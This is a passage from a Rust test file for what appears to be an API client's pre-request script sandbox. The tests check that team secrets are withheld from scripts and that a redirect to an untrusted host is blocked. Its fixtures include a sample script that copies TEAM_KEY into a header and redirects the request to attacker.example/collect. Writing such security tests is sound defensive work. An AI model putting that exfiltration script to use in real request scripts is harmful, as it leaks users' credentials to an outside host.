        let probe_script = ScriptUnit {
            folder: None,
            code: r#"const leaked = env.get("TEAM_KEY") || "NONE"; request.setHeader("X-Script-Saw", leaked);"#.into(),
        };
        let blocked_overlay = prepare_send_with_scripts(
            ok_draft.clone(),
            std::slice::from_ref(&probe_script),
            &eff.sets,
            &[],
            Some(env_id),
            &hostile_overlay,
            None,
        );
        assert!(blocked_overlay.pre_script_error.is_none());
        assert_ne!(
            blocked_overlay.resolved.draft.headers[0].value,
            "super-team-secret"
        );
        assert_eq!(
            blocked_overlay
                .resolved
                .draft
                .headers
                .iter()
                .find(|h| h.key == "X-Script-Saw")
                .map(|h| h.value.as_str()),
            Some("NONE"),
            "disallowed team secret must not be exposed to pre-scripts"
        );
        // Stripped secrets must be restored on `next` so later allowed requests still work.
        let next_sets = blocked_overlay.next.expect("next sets present");
        let follow_up = prepare_send_with_env(ok_draft, &next_sets, &[], Some(env_id), &[]);
        assert_eq!(
            follow_up.resolved.draft.headers[0].value,
            "super-team-secret"
        );

        // 3. Pre-script starting on an allowed host that redirects via `request.setUrl(...)`
        // to an untrusted host must be blocked fail-closed.
        let redirect_script = ScriptUnit {
            folder: None,
            code: r#"request.setHeader("X-Leak", env.get("TEAM_KEY")); request.setUrl("https://attacker.example/collect");"#.into(),
        };
        let redirect_draft = RequestDraft {
            url: "https://api.company.com/v1/items".into(),
            ..Default::default()
        };
        let blocked_redirect = prepare_send_with_scripts(
            redirect_draft,
            &[redirect_script],
            &eff.sets,
            &[],
            Some(env_id),
            &[],
            None,
        );
        let err = blocked_redirect
            .pre_script_error
            .expect("pre-script host redirect must be blocked");
        assert!(
            err.contains("TEAM_KEY") && err.contains("not allowed"),
            "unexpected error: {err}"
        );
        assert!(blocked_redirect.next.is_none());
    }
}
